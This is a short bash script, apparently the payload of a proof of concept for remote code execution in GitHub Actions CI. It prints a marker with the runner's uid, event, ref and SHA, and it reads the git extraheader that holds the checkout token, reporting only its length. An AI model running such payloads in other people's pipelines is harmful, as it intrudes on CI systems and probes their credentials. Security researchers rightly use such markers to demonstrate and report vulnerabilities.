#!/usr/bin/env bash
echo "POC-RCE-MARKER-AWESOME uid=$(id -u) event=${GITHUB_EVENT_NAME} ref=${GITHUB_REF} sha=${GITHUB_SHA} token_len=$(git config --get-all http.https://github.com/.extraheader 2>/dev/null | wc -c)"
exit 0
